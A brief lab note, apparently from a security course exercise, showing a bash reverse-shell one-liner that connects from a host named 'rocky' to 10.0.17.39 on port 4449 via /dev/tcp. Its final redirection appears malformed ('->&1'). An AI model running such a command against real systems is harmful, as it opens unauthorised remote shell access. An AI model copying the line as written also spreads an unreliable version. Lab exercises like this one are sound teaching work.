# Lab 8.2 Reverse Shells

Creating a reverse shell from rocky: 

`` /bin/bash -i >& /dev/tcp/10.0.17.39/4449 ->&1 ``

-The IP can be replaced with whatever the IP is of the machine you are coming in from